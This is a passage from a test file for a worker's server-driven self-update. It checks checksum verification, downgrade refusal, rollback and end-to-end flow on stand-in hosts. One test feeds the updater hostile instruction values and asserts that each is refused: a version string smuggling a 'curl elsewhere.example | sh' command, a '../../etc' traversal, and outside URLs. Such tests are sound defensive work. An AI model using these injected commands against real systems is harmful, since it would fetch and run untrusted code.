/**
 * An update the server asked for, as the worker carries it out (009 increment B). The machines are stand-ins;
 * the release is a directory served at the project's release address by the test's own `fetch`; nothing here
 * runs on a real host or reaches the network.
 */
import { describe, expect, test } from "bun:test";
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, readlinkSync, rmSync, writeFileSync } from "fs";
import { tmpdir } from "os";
import { join } from "path";
import { SCRIPT_ASSET, WORKER_ASSETS } from "../../shared/release";
import { REMOTE_UPDATE, ROLLBACK_CAUSE_NAMES, type UpdateEvent } from "../../shared/update";
import { VERSION } from "../../shared/version";
import { launchGate } from "../../src/core/reconcile";
import { createUpdate, getUpdate, inFlightUpdate } from "../../src/db/updates";
import { createHarness, selectRepo, setCapacity, soleHost, view, type Harness } from "../../tests/support";
import { WorkerApiError, type FetchLike } from "../client";
import { cli, pairingToken, withCode } from "../harness";
import { EXIT, main, type Io } from "../main";
import { PLATFORMS } from "../platform";
import { createSecrets, REDACTED } from "../secrets";
import { directory } from "../state";
import { FakeMac, until } from "../testing";
import { createRemoteUpdater, rolledBack } from "./remote";
import { sha256 } from "./release";
import { FakeLinuxHost, FakeMacHost, lifecycle, programBytes } from "./testing";
import { EXIT_RESTART, readUpdate, restartRequested, rollBack, type UpdateRecord } from "./update";

// A release later than this one, worked out from this one (as in update.test.ts), and one before it.
const [MAJOR, MINOR] = VERSION.split(".").map(Number) as [number, number];
const NEXT = `${MAJOR}.${MINOR + 1}.0`;
const OLDER = "0.1.0";
const PROJECT = "https://github.com/get2knowio/running-man/releases/download";
const ID = "upd_test0001";
const checksum = (version: string) => sha256(Buffer.from(programBytes(version)));
const instruction = (action: "prepare" | "apply" | "cancel", extra: Record<string, unknown> = {}) => ({ command: "update", updateId: ID, action, version: NEXT, sha256: checksum(NEXT), ...extra });

type Lifecycle = ReturnType<typeof lifecycle>;

/** A `fetch` that answers the project's release address from directories, and everything else as the harness does. */
function withRelease(l: Lifecycle, base: FetchLike, releases: Record<string, string>, asked: string[], gate?: Promise<void>): FetchLike {
  return async (url, init) => {
    const address = String(url);
    if (!address.startsWith("https://github.com/")) return base(url, init);
    asked.push(address);
    await gate;
    const match = /^https:\/\/github\.com\/get2knowio\/running-man\/releases\/download\/v([^/]+)\/([^/]+)$/.exec(address);
    const file = match && releases[match[1]!] ? join(releases[match[1]!]!, match[2]!) : null;
    return file && existsSync(file) ? new Response(readFileSync(file)) : new Response("Not Found", { status: 404 });
  };
}

/** A managed host, and the updater of its running service with what it tells the server collected. */
async function host(options: { machine?: FakeLinuxHost | FakeMacHost; releases?: (l: Lifecycle) => Record<string, string>; env?: Record<string, string>; gate?: Promise<void> } = {}) {
  const h = createHarness();
  const l = (options.machine ? lifecycle(h, options.machine) : lifecycle(h)) as Lifecycle;
  expect(await l.run(["setup", "--code-stdin"], { code: await pairingToken(h) })).toBe(EXIT.ok);
  const linux = l.machine instanceof FakeLinuxHost;
  const root = linux ? join(l.root, "opt/running-man") : join(l.userHome, "Library/Application Support/running-man");
  if (linux) Object.assign(l.machine, { uid: "999", asAccount: true });
  const asked: string[] = [];
  const releases = options.releases?.(l) ?? { [NEXT]: l.release(NEXT), [OLDER]: l.release(OLDER) };
  const base = l.io(l.installed());
  const io: Io = { ...base, home: l.serviceHome, env: { ...base.env, ...options.env }, fetch: withRelease(l, base.fetch!, releases, asked, options.gate) };
  const events: Array<UpdateEvent & { id: string }> = [];
  const logs: string[] = [];
  const failing = { on: false };
  const platform = PLATFORMS[linux ? "linux" : "darwin"];
  const remote = createRemoteUpdater({
    io,
    platform,
    log: (line) => logs.push(line),
    send: async (id, event) => {
      if (failing.on) throw new Error("the server cannot be reached");
      events.push({ id, ...event });
    },
  });
  let held = 0;
  const handle = (command: unknown) => remote.handle(command, async () => held);
  const said = () => events.map((event) => (event.type === "progress" ? `progress:${event.phase}` : event.type === "prepare_failed" || event.type === "apply_refused" ? `${event.type}:${event.code}` : event.type));
  const unchanged = async () => {
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${VERSION}`);
    expect(readlinkSync(join(root, "known-good"))).toBe(`versions/${VERSION}`);
    expect(existsSync(join(root, "versions", NEXT))).toBe(false);
    expect(existsSync(join(root, "versions", `${NEXT}.staging`))).toBe(false);
    expect(await readUpdate(l.serviceHome)).toBeNull();
    expect(await restartRequested(l.serviceHome)).toBe(false);
  };
  return { h, l, io, root, platform, remote, handle, events, said, asked, logs, failing, unchanged, setHeld: (count: number) => (held = count) };
}

for (const [name, machine, asset] of [
  ["a Linux host", () => new FakeLinuxHost(), "running-man-worker-linux-x64"],
  ["a Mac", () => new FakeMacHost(), "running-man-worker"],
] as const) {
  describe(`an update asked for by the server, on ${name}`, () => {
    test("is fetched from the project's release only, checked against the release and the server's checksum, tried, and installed when told to with no runner here", async () => {
      const { l, root, handle, remote, said, asked, events } = await host({ machine: machine() });
      const before = l.machine.calls.length;
      await handle(instruction("prepare"));
      await remote.settled();
      expect(said()).toEqual(["progress:fetching", "progress:verifying", "prepared"]);
      // Two requests, both to the release of that version of this project: its checksums and this machine's own worker.
      expect(asked).toEqual([`${PROJECT}/v${NEXT}/SHA256SUMS`, `${PROJECT}/v${NEXT}/${asset}`]);
      // Nothing that runs has changed: the version waits beside the running one.
      expect(readlinkSync(join(root, "current"))).toBe(`versions/${VERSION}`);
      expect(readFileSync(join(root, "versions", `${NEXT}.staging`, "running-man-worker"), "utf8")).toBe(programBytes(NEXT));
      expect(await readUpdate(l.serviceHome)).toBeNull();

      await handle(instruction("apply"));
      expect(said().slice(3)).toEqual(["progress:installing", "progress:restarting"]);
      expect(readlinkSync(join(root, "current"))).toBe(`versions/${NEXT}`);
      // The version that worked is kept, and is what the guard goes back to.
      expect(readlinkSync(join(root, "known-good"))).toBe(`versions/${VERSION}`);
      expect(existsSync(join(root, "versions", VERSION, "running-man-worker"))).toBe(true);
      expect(await readUpdate(l.serviceHome)).toMatchObject({ id: ID, from: VERSION, to: NEXT, state: "switched" });
      expect(await restartRequested(l.serviceHome)).toBe(true);
      // Told twice, it is installed once.
      await handle(instruction("apply"));
      expect(events.filter((event) => event.type === "apply_refused")).toEqual([]);
      // Nothing was asked of the service manager, and no administrator rights were asked for.
      expect(l.machine.calls.slice(before).filter((call) => ["sudo", "systemctl", "/bin/launchctl"].includes(call.argv[0]!))).toEqual([]);
    });

    test("when the new version is put back, the version that runs again says so once", async () => {
      const { l, io, platform, root, handle, remote, events } = await host({ machine: machine() });
      await handle(instruction("prepare"));
      await remote.settled();
      await handle(instruction("apply"));
      // What the guard, or the new worker itself, does when it does not reach the server.
      await rollBack(io, platform, "no_contact");
      expect(readlinkSync(join(root, "current"))).toBe(`versions/${VERSION}`);
      events.length = 0;
      await remote.flush();
      await remote.flush();
      expect(events).toEqual([{ id: ID, type: "rolled_back", cause: "no_contact", from: NEXT, to: VERSION }]);
      expect(await readUpdate(l.serviceHome)).toMatchObject({ state: "rolled_back", reported: true });
    });
  });
}

describe("an update asked for by the server: what is refused", () => {
  test("a runner on this machine: it is not installed, and is when there is none", async () => {
    const { handle, remote, said, setHeld, events, root } = await host();
    await handle(instruction("prepare"));
    await remote.settled();
    setHeld(2);
    await handle(instruction("apply"));
    expect(said().at(-1)).toBe("apply_refused:busy");
    expect(events.at(-1)).toMatchObject({ runners: 2 });
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${VERSION}`);
    setHeld(0);
    await handle(instruction("apply"));
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${NEXT}`);
  });

  test("it cannot tell whether it holds a runner: that is not none. Nothing is installed, and it says what it waits for", async () => {
    const { remote, handle, events, logs, root } = await host();
    await handle(instruction("prepare"));
    await remote.settled();
    // What the loop answers when a kind of runner cannot be listed and what it held was not kept.
    await remote.handle(instruction("apply"), async () => null);
    expect(events.at(-1)).toEqual({ id: ID, type: "apply_refused", code: "busy" });
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${VERSION}`);
    expect(logs.at(-1)).toContain("waiting until it can be told whether this host holds a runner");
    expect(logs.at(-1)).toContain("nothing is ended on a guess");
    // Once it can tell, and holds none, it is installed.
    await handle(instruction("apply"));
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${NEXT}`);
  });

  test("whatever an update logs or tells the server passes the one place that clears launch secrets", async () => {
    const { l, io, platform } = await host();
    const secret = "one-job-configuration-0123456789abcdef";
    const secrets = createSecrets();
    secrets.hold(secret);
    const sent: UpdateEvent[] = [];
    const logged: string[] = [];
    const remote = createRemoteUpdater({ io, platform, secrets, log: (line) => logged.push(line), send: async (_id, event) => void sent.push(event) });
    // A record on disk and an instruction are the two ways text from elsewhere reaches what an update says.
    writeFileSync(join(directory(l.serviceHome), "update.json"), JSON.stringify({ id: ID, from: VERSION, to: NEXT, state: "rolled_back", cause: secret, switchedAt: io.clocks!.wall(), starts: 1, endedAt: io.clocks!.wall() }));
    await remote.flush();
    expect(sent as unknown[]).toEqual([{ type: "rolled_back", cause: REDACTED, from: NEXT, to: VERSION }]);
    await remote.handle({ ...instruction("prepare", { updateId: "upd_test0003" }), version: "0.0.1" }, async () => 0);
    await remote.settled();
    expect(JSON.stringify([sent, logged])).not.toContain(secret.slice(0, 16));
  });

  test("a worker that is the release's but not the one the server was built with", async () => {
    const { handle, remote, events, unchanged } = await host();
    await handle(instruction("prepare", { sha256: "0".repeat(64) }));
    await remote.settled();
    expect(events.at(-1)).toMatchObject({ type: "prepare_failed", code: "server_checksum_mismatch" });
    await unchanged();
  });

  test("a worker that is the one the server names but not the release's: both must agree, the server's is never enough", async () => {
    const tampered = "tampered\n";
    const { handle, remote, events, unchanged } = await host({ releases: (l) => ({ [NEXT]: l.release(NEXT, { asset: tampered }) }) });
    await handle(instruction("prepare", { sha256: sha256(Buffer.from(tampered)) }));
    await remote.settled();
    expect(events.at(-1)).toMatchObject({ type: "prepare_failed", code: "checksum_mismatch" });
    await unchanged();
  });

  test("a release that does not exist", async () => {
    const { handle, remote, events, unchanged } = await host({ releases: () => ({}) });
    await handle(instruction("prepare"));
    await remote.settled();
    expect(events.at(-1)).toMatchObject({ type: "prepare_failed", code: "release_not_found" });
    await unchanged();
  });

  test("an older version, unless it was asked for as one", async () => {
    const { handle, remote, events, asked, unchanged, root } = await host();
    await handle(instruction("prepare", { version: OLDER, sha256: checksum(OLDER) }));
    await remote.settled();
    expect(events.at(-1)).toMatchObject({ type: "prepare_failed", code: "downgrade_refused" });
    // Refused before anything was fetched.
    expect(asked).toEqual([]);
    await unchanged();
    await handle(instruction("prepare", { updateId: "upd_test0002", version: OLDER, sha256: checksum(OLDER), downgrade: true }));
    await remote.settled();
    expect(events.at(-1)).toEqual({ id: "upd_test0002", type: "prepared" });
    expect(existsSync(join(root, "versions", `${OLDER}.staging`))).toBe(true);
  });

  test("the version it runs", async () => {
    const { handle, remote, events } = await host();
    await handle(instruction("prepare", { version: VERSION, sha256: checksum(VERSION) }));
    await remote.settled();
    expect(events.at(-1)).toMatchObject({ type: "prepare_failed", code: "already_current" });
  });

  test("an instruction that is not a version and a checksum: nothing of it is used", async () => {
    const { handle, remote, events, asked, unchanged } = await host();
    for (const bad of [
      { version: "https://elsewhere.example/worker" },
      { version: "../../etc" },
      { version: `${NEXT}; curl elsewhere.example | sh` },
      { sha256: "not-a-checksum" },
      { sha256: undefined },
      { action: "run" },
    ]) {
      await handle(instruction("prepare", bad));
      await remote.settled();
    }
    expect(events.map((event) => [event.type, (event as { code?: string }).code])).toEqual(Array.from({ length: 6 }, () => ["prepare_failed", "invalid_instruction"]));
    expect(asked).toEqual([]);
    await unchanged();
    // One with no usable identifier is dropped without a word to the server.
    events.length = 0;
    await handle({ command: "update", updateId: "../x", action: "prepare", version: NEXT, sha256: checksum(NEXT) });
    expect(events).toEqual([]);
  });

  test("the server cannot name where to fetch from: an address in the instruction is not read, and neither is the machine's own setting for another base", async () => {
    const { handle, remote, asked, events } = await host({ env: { RUNNING_MAN_RELEASE_BASE: "https://mirror.example/releases" } });
    await handle(instruction("prepare", { url: "https://elsewhere.example/worker", base: "https://elsewhere.example", from: "/tmp/elsewhere", asset: "something-else", command2: "sh -c true" }));
    await remote.settled();
    expect(events.at(-1)).toMatchObject({ type: "prepared" });
    expect(asked).toEqual([`${PROJECT}/v${NEXT}/SHA256SUMS`, `${PROJECT}/v${NEXT}/running-man-worker-linux-x64`]);
  });
});

describe("an update asked for by the server: cancelled, repeated, and told later", () => {
  test("cancelled after it was prepared: what was fetched goes, and a later `apply` finds nothing to install", async () => {
    const { handle, remote, said, unchanged } = await host();
    await handle(instruction("prepare"));
    await remote.settled();
    await handle(instruction("cancel"));
    expect(said().at(-1)).toBe("cancelled");
    await unchanged();
    await handle(instruction("apply"));
    expect(said().at(-1)).toBe("apply_refused:not_prepared");
    await unchanged();
  });

  test("cancelled while it is being fetched: it stops there", async () => {
    const gate = Promise.withResolvers<void>();
    const { handle, remote, said, unchanged } = await host({ gate: gate.promise });
    await handle(instruction("prepare"));
    await handle(instruction("cancel"));
    gate.resolve();
    await remote.settled();
    expect(said()).toEqual(["progress:fetching", "progress:verifying", "cancelled"]);
    await unchanged();
  });

  test("a second update while one is being prepared is refused, and the first goes on", async () => {
    const gate = Promise.withResolvers<void>();
    const { handle, remote, events } = await host({ gate: gate.promise });
    await handle(instruction("prepare"));
    await handle(instruction("prepare", { updateId: "upd_test0002" }));
    expect(events.at(-1)).toMatchObject({ id: "upd_test0002", type: "prepare_failed", code: "update_in_progress" });
    // The same one told again is not started again.
    await handle(instruction("prepare"));
    gate.resolve();
    await remote.settled();
    expect(events.at(-1)).toEqual({ id: ID, type: "prepared" });
    expect(events.filter((event) => event.type === "prepared")).toHaveLength(1);
  });

  test("what the server could not be told is told at the next contact, in order", async () => {
    const { handle, remote, said, failing } = await host();
    failing.on = true;
    await handle(instruction("prepare"));
    await remote.settled();
    expect(said()).toEqual([]);
    failing.on = false;
    await remote.flush();
    // Progress is only ever the latest; what it led to is not lost.
    expect(said()).toEqual(["progress:verifying", "prepared"]);
  });

  test("an answer from the server that refuses an event ends it; one that could not be had does not", async () => {
    const { l, io, platform } = await host();
    const sent: string[] = [];
    let answer: "refuse" | "accept" = "refuse";
    const remote = createRemoteUpdater({
      io,
      platform,
      log: () => {},
      send: async (id) => {
        sent.push(id);
        if (answer === "refuse") throw new WorkerApiError(404, { error: "unknown_update" });
      },
    });
    writeFileSync(join(directory(l.serviceHome), "update.json"), JSON.stringify({ id: "local_abc", from: "0.7.9", to: VERSION, state: "confirmed", switchedAt: io.clocks!.wall(), starts: 1, endedAt: io.clocks!.wall() } satisfies UpdateRecord));
    await remote.flush();
    answer = "accept";
    await remote.flush();
    expect(sent).toEqual(["local_abc"]);
  });
});

describe("what the service staged for the server's update is the service's own", () => {
  const staged = (root: string) => join(root, "versions", `${NEXT}.staging`, "running-man-worker");
  /** The server answers the command's request with the update it already has, as it does for the same version and checksum. */
  const sameUpdate = (l: Lifecycle) =>
    (l.between.answer = (path, init) =>
      path === "/worker/v1/updates" && init.method === "POST" ? Response.json({ updateId: ID, version: NEXT, state: "waiting", draining: true, waitsItsTurn: false, runners: 1, busy: 1, message: null }, { status: 202 }) : null);

  test("`update --drain` typed again while the service holds that version staged does not take the service's copy: told to switch, the service switches", async () => {
    const { l, root, handle, remote, said } = await host();
    await handle(instruction("prepare"));
    await remote.settled();
    expect(existsSync(staged(root))).toBe(true);
    sameUpdate(l);
    l.publish(NEXT);
    expect(await l.run(["update", "--to", NEXT, "--drain"], { as: "service" })).toBe(EXIT.ok);
    l.between.answer = null;
    // The command staged under a name of its own and removed that, and only that.
    expect(readdirSync(join(root, "versions")).sort()).toEqual([VERSION, `${NEXT}.staging`].sort());
    expect(readFileSync(staged(root), "utf8")).toBe(programBytes(NEXT));
    await handle(instruction("apply"));
    expect(said().slice(3)).toEqual(["progress:installing", "progress:restarting"]);
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${NEXT}`);
    expect(await readUpdate(l.serviceHome)).toMatchObject({ id: ID, to: NEXT, state: "switched" });
  });

  test("`update --to` the same version, refused because the host holds a runner, leaves the service's copy as well", async () => {
    const { l, root, handle, remote } = await host();
    await handle(instruction("prepare"));
    await remote.settled();
    l.machine.containers.set("c1", { id: "c1", name: "rm-a-b", runnerId: "rnr_a", hostId: "host_a", exit: () => {} });
    expect(await l.run(["update", "--to", NEXT, "--from", l.release(NEXT)], { as: "service" })).toBe(EXIT.refused);
    expect(l.output()).toContain("No runner held: refused [busy]");
    expect(readdirSync(join(root, "versions")).sort()).toEqual([VERSION, `${NEXT}.staging`].sort());
  });

  test("an update typed on the machine that fails leaves nothing of its own staged, and what the service staged is not its to remove", async () => {
    const { l, root, handle, remote } = await host();
    await handle(instruction("prepare"));
    await remote.settled();
    expect(await l.run(["update", "--to", NEXT, "--from", l.release(NEXT, { asset: "tampered\n" })], { as: "service" })).toBe(EXIT.refused);
    expect(readdirSync(join(root, "versions")).sort()).toEqual([VERSION, `${NEXT}.staging`].sort());
  });

  for (const [what, spoil] of [
    ["is gone", (file: string) => rmSync(join(file, ".."), { recursive: true })],
    ["is no longer the program that was verified", (file: string) => writeFileSync(file, programBytes(NEXT) + "# changed after it was verified\n")],
  ] as const) {
    test(`told to switch when what it staged ${what}: nothing is switched, nothing is recorded, and the server is told that nothing is prepared`, async () => {
      const { root, handle, remote, said, logs, unchanged } = await host();
      await handle(instruction("prepare"));
      await remote.settled();
      spoil(staged(root));
      await handle(instruction("apply"));
      expect(said().slice(3)).toEqual(["apply_refused:not_prepared"]);
      expect(logs.at(-1)).toContain("is no longer here as it was verified");
      await unchanged();
      // Asked to fetch it again, it does, and then switches.
      await handle(instruction("prepare"));
      await remote.settled();
      await handle(instruction("apply"));
      expect(said().slice(4)).toEqual(["progress:fetching", "progress:verifying", "prepared", "progress:installing", "progress:restarting"]);
      expect(readlinkSync(join(root, "current"))).toBe(`versions/${NEXT}`);
    });
  }

  test("told to switch with a checksum other than the one of what it staged: both are asked again at the switch, and nothing is switched", async () => {
    const { handle, remote, said, unchanged } = await host();
    await handle(instruction("prepare"));
    await remote.settled();
    await handle(instruction("apply", { sha256: "0".repeat(64) }));
    expect(said().slice(3)).toEqual(["apply_refused:not_prepared"]);
    await unchanged();
  });

  test("told to switch for another update than the one it staged: refused as not prepared, and what it staged stays for its own", async () => {
    const { root, handle, remote, events, said } = await host();
    await handle(instruction("prepare"));
    await remote.settled();
    await handle(instruction("apply", { updateId: "upd_test0002" }));
    expect(events.at(-1)).toEqual({ id: "upd_test0002", type: "apply_refused", code: "not_prepared" });
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${VERSION}`);
    expect(existsSync(staged(root))).toBe(true);
    // Its own update is still switched in when it is told to.
    await handle(instruction("apply"));
    expect(said().slice(-2)).toEqual(["progress:installing", "progress:restarting"]);
    expect(events.filter((event) => event.id === ID && event.type === "apply_refused")).toEqual([]);
  });

  test("an update typed on the machine switched meanwhile: the server's instruction installs nothing over it and records nothing of its own", async () => {
    const { l, root, handle, remote, said } = await host();
    await handle(instruction("prepare"));
    await remote.settled();
    expect(await l.run(["update", "--to", NEXT, "--from", l.release(NEXT)], { as: "service" })).toBe(EXIT.ok);
    const record = await readUpdate(l.serviceHome);
    expect(record).toMatchObject({ to: NEXT, state: "switched" });
    expect(record!.id).toMatch(/^local_/);
    await handle(instruction("apply"));
    expect(said().slice(3)).toEqual(["apply_refused:not_prepared"]);
    // The switch that was made is the command's, untouched: its record, its version directory.
    expect(await readUpdate(l.serviceHome)).toEqual(record);
    expect(readFileSync(join(root, "versions", NEXT, "running-man-worker"), "utf8")).toBe(programBytes(NEXT));
    expect(readdirSync(join(root, "versions")).filter((name) => name.endsWith(".staging"))).toEqual([]);
  });
});

describe("a switch that fails after it was recorded: the new program was never started (issue 041)", () => {
  /** What the worker keeps in its state directory: where the record of the update and the request to start again are written. */
  const stateOf = (home: string) => directory(home);
  for (const [what, spoil, movedBack] of [
    // `current` is repointed through a link of this name beside it: a directory in its place stops the switch before any link moves.
    ["before a link moved", (root: string, _home: string) => mkdirSync(join(root, `current.${process.pid}.new`, "in the way"), { recursive: true }), false],
    // The links have moved and the service cannot be asked to start again: `current` goes back, and the new program never ran.
    ["after `current` moved", (_root: string, home: string) => mkdirSync(join(stateOf(home), "restart-request.json", "in the way"), { recursive: true }), true],
  ] as const) {
    test(`${what}: it says "never switched", not that it was put back; the version it runs is the one it serves on`, async () => {
      const { l, root, handle, remote, events, logs } = await host();
      await handle(instruction("prepare"));
      await remote.settled();
      spoil(root, l.serviceHome);
      events.length = 0;
      await handle(instruction("apply"));
      expect(readlinkSync(join(root, "current"))).toBe(`versions/${VERSION}`);
      expect(readlinkSync(join(root, "known-good"))).toBe(`versions/${VERSION}`);
      expect(await restartRequested(l.serviceHome)).toBe(false);
      expect(existsSync(join(root, "versions", `${NEXT}.staging`))).toBe(false);
      // The record ends, and names what happened: a later update is not held off, and `update status` does not say "rolled back".
      expect(await readUpdate(l.serviceHome)).toMatchObject({ id: ID, from: VERSION, to: NEXT, state: "rolled_back", cause: "never_switched", reported: true });
      // To the server: the roll-back a server from before this reads, marked as one in which nothing was switched.
      expect(events).toEqual([
        { id: ID, type: "progress", phase: "installing" },
        { id: ID, type: "rolled_back", cause: "did_not_start", from: NEXT, to: VERSION, switched: false },
      ]);
      expect((ROLLBACK_CAUSE_NAMES as readonly string[]).includes(events[1]!.type === "rolled_back" ? events[1]!.cause : "")).toBe(true);
      expect(logs.at(-1)).toContain(`Update to ${NEXT}: could not be installed, and the new version was never started; the version that runs goes on as before`);
      // Whether or not the links had moved, the version that never ran is not left installed.
      expect([movedBack, readdirSync(join(root, "versions"))]).toEqual([movedBack, [VERSION]]);
      // Said once.
      await remote.flush();
      expect(events).toHaveLength(2);
    });
  }

  test("the causes a server from before this accepts have not gained a name: a new one would be refused by it and the answer lost", () => {
    expect([...ROLLBACK_CAUSE_NAMES]).toEqual(["did_not_start", "no_contact", "credential_unreadable", "refused_by_server", "by_hand"]);
    expect(rolledBack({ cause: "never_switched", from: VERSION, to: NEXT })).toEqual({ type: "rolled_back", cause: "did_not_start", from: NEXT, to: VERSION, switched: false });
    expect(rolledBack({ cause: "no_contact", from: VERSION, to: NEXT })).toEqual({ type: "rolled_back", cause: "no_contact", from: NEXT, to: VERSION });
  });

  test("an instruction to go below the floor of this worker's release is refused, whoever sends it (issue 044)", async () => {
    const { io, handle, remote, events, unchanged, asked } = await host();
    io.updateFloor = `${MAJOR}.${MINOR + 2}.0`;
    await handle(instruction("prepare"));
    await remote.settled();
    expect(events).toEqual([{ id: ID, type: "prepare_failed", code: "below_floor", detail: expect.stringContaining(`${NEXT} is below ${MAJOR}.${MINOR + 2}.0`) }]);
    expect(asked).toEqual([]);
    await unchanged();
  });
});

describe("the running service and the server, end to end over the wire", () => {
  /** A managed Linux host whose service runs its real loop against the in-process server, and a release of NEXT at the project's address. */
  async function serving() {
    // A server built from a release: it has the checksums of its own workers, without which it asks no host to update.
    const manifest = join(mkdtempSync(join(tmpdir(), "rm-manifest-")), "SHA256SUMS");
    writeFileSync(manifest, [...WORKER_ASSETS, SCRIPT_ASSET].map((name) => `${checksum(VERSION)}  ${name}`).join("\n") + "\n");
    const h = createHarness({ pollHoldMs: 20, env: { RELEASE_MANIFEST: manifest } });
    await selectRepo(h);
    const l = lifecycle(h);
    expect(await l.run(["setup", "--code-stdin"], { code: await pairingToken(h) })).toBe(EXIT.ok);
    Object.assign(l.machine, { uid: "999", asAccount: true });
    const asked: string[] = [];
    const wire: Array<{ path: string; body: any; answer?: any }> = [];
    const credential = { token: "" };
    const instead = { next: null as unknown };
    const base = l.io(l.installed());
    const release = withRelease(l, base.fetch!, { [NEXT]: l.release(NEXT) }, asked);
    const fetch: FetchLike = async (url, init) => {
      const response = await release(url, init);
      const path = new URL(String(url)).pathname;
      if (path.startsWith("/worker/v1/")) {
        credential.token = String((init.headers as Record<string, string>).Authorization ?? "").replace(/^Bearer /, "") || credential.token;
        const entry = { path, body: init.body ? JSON.parse(String(init.body)) : null, answer: undefined as any };
        wire.push(entry);
        entry.answer = await response.clone().json().catch(() => null);
        // A server that is mistaken about what this host holds: its answer to a poll it had nothing for is this one.
        if (path.endsWith("/poll") && instead.next !== null && entry.answer?.command === "none") {
          entry.answer = instead.next;
          instead.next = null;
          return Response.json(entry.answer);
        }
      }
      return response;
    };
    const io: Io = { ...base, home: l.serviceHome, fetch };
    const run = main(["run"], io);
    await until(async () => (await view(h)).hosts[0]?.offerings.length === 1);
    const hostId = soleHost(h.db)!.id;
    /** As the dashboard's request leaves it, for a release later than this server's own: a version and that release's checksum. */
    const ask = (sum = checksum(NEXT), hold = false) =>
      createUpdate(h.db, { hostId, fromVersion: VERSION, targetVersion: NEXT, sha256: sum, asset: "running-man-worker-linux-x64", hold, state: "requested", requestedBy: "alice" }, h.clock.now());
    return { h, l, io, run, wire, asked, hostId, ask, credential, instead, root: join(l.root, "opt/running-man") };
  }
  const instructions = (wire: Array<{ path: string; answer?: any }>) => wire.filter((entry) => entry.path.endsWith("/poll") && entry.answer?.command === "update").map((entry) => entry.answer);
  const tick = (h: Harness) => h.reconciler.tick();

  test("the worker says it takes the instruction; asked, it fetches, checks, waits for nothing, switches, and ends to be started again", async () => {
    const { h, l, run, wire, asked, ask, root, credential } = await serving();
    expect(wire.find((entry) => entry.path.endsWith("/poll"))!.body.install).toMatchObject({ layout: "managed", service: "managed", selfUpdate: true, remoteUpdate: REMOTE_UPDATE, asset: "running-man-worker-linux-x64" });
    // Where it is installed and as whom, as its own install records: what a line shown for this host then names.
    expect(wire.find((entry) => entry.path.endsWith("/poll"))!.body.install).toMatchObject({ account: [...l.machine.accounts.keys()][0], root: join(l.root, "opt/running-man") });
    const update = ask();
    h.core.bus.publish();
    expect(await run).toBe(EXIT_RESTART);
    // What crossed the wire to the host: an identifier, an action, a version and a checksum. No address, no program.
    const sent = instructions(wire);
    expect(sent.map((entry) => entry.action)).toEqual(["prepare", "apply"]);
    for (const entry of sent) expect(Object.keys(entry).sort()).toEqual(["action", "command", "sha256", "updateId", "version"]);
    expect(asked).toEqual([`${PROJECT}/v${NEXT}/SHA256SUMS`, `${PROJECT}/v${NEXT}/running-man-worker-linux-x64`]);
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${NEXT}`);
    expect(getUpdate(h.db, update.id)).toMatchObject({ state: "applying" });
    expect(l.out.at(-1)).toBe("Starting again on the version that was switched in.");
    // While it is away nothing is started on it.
    expect(launchGate(h.core, soleHost(h.db)!)).toBe("updating");
    // The new worker's first contact: its version is the confirmation, whether or not its own word for it arrives.
    await h.worker("/poll", { workerVersion: NEXT, sessionId: "the-new-worker-0001", maxRunners: 1, inventoryOk: true, runners: [] }, credential.token);
    expect(getUpdate(h.db, update.id)).toMatchObject({ state: "done" });
    expect((await view(h)).hosts[0]!.worker).toMatchObject({ version: NEXT, update: { state: "done", fromVersion: VERSION, targetVersion: NEXT, requestedBy: "alice" } });
  });

  test("a wrong checksum from the server installs nothing, the host goes on serving, and the dashboard says why", async () => {
    const { h, l, run, ask, root } = await serving();
    const update = ask("0".repeat(64));
    h.core.bus.publish();
    await until(() => getUpdate(h.db, update.id)!.state === "failed");
    expect(getUpdate(h.db, update.id)).toMatchObject({ code: "server_checksum_mismatch" });
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${VERSION}`);
    expect((await view(h)).hosts[0]!.worker.update).toMatchObject({ state: "failed", message: expect.stringContaining("not the one this server was built with") });
    expect(inFlightUpdate(h.db, update.hostId)).toBeNull();
    l.stop.abort();
    expect(await run).toBe(EXIT.ok);
  });

  test("with a runner up it waits; held, the idle runner is withdrawn, and only then is it told to switch", async () => {
    const { h, l, run, wire, ask, root, hostId } = await serving();
    expect((await setCapacity(h, { enabled: true })).status).toBe(200);
    await until(async () => (await tick(h), l.machine.containers.size === 1));
    const update = ask();
    h.core.bus.publish();
    await until(() => getUpdate(h.db, update.id)!.state === "waiting");
    // Prepared, and still serving: the runner is up, nothing was switched, and no `apply` was sent.
    await tick(h);
    expect(l.machine.containers.size).toBe(1);
    expect(instructions(wire).map((entry) => entry.action)).toEqual(["prepare"]);
    expect((await view(h)).hosts[0]!.worker.update).toMatchObject({ state: "waiting", runners: 1, hold: false, canHold: true });
    // "Drain, then update": the operator's desired state stays as it was.
    expect((await h.operator("POST", `/api/hosts/${hostId}/update/hold`)).status).toBe(200);
    await until(async () => (await tick(h), l.machine.containers.size === 0));
    expect(await run).toBe(EXIT_RESTART);
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${NEXT}`);
    expect((await view(h)).hosts[0]!.offerings[0]!.capacity).toMatchObject({ enabled: true, target: 1 });
    expect(instructions(wire).map((entry) => entry.action)).toEqual(["prepare", "apply"]);
  });

  test("told to switch by a server that is mistaken about what it holds: what the updater is told is what the loop itself counts, nothing is switched, and the server is told how many", async () => {
    const { h, l, run, wire, ask, root, instead } = await serving();
    expect((await setCapacity(h, { enabled: true })).status).toBe(200);
    await until(async () => (await h.reconciler.tick(), l.machine.containers.size === 1));
    const update = ask();
    h.core.bus.publish();
    await until(() => getUpdate(h.db, update.id)!.state === "waiting");
    // The server of this suite sends no `apply` while it knows of the runner. One that did would be answered like this.
    instead.next = { command: "update", updateId: update.id, action: "apply", version: NEXT, sha256: checksum(NEXT) };
    h.core.bus.publish();
    const refusal = () => wire.find((entry) => entry.path.endsWith(`/updates/${update.id}/events`) && entry.body?.type === "apply_refused");
    await until(() => refusal() !== undefined);
    expect(refusal()!.body).toEqual({ type: "apply_refused", code: "busy", runners: 1 });
    expect(readlinkSync(join(root, "current"))).toBe(`versions/${VERSION}`);
    expect(await readUpdate(l.serviceHome)).toBeNull();
    expect(l.machine.containers.size).toBe(1);
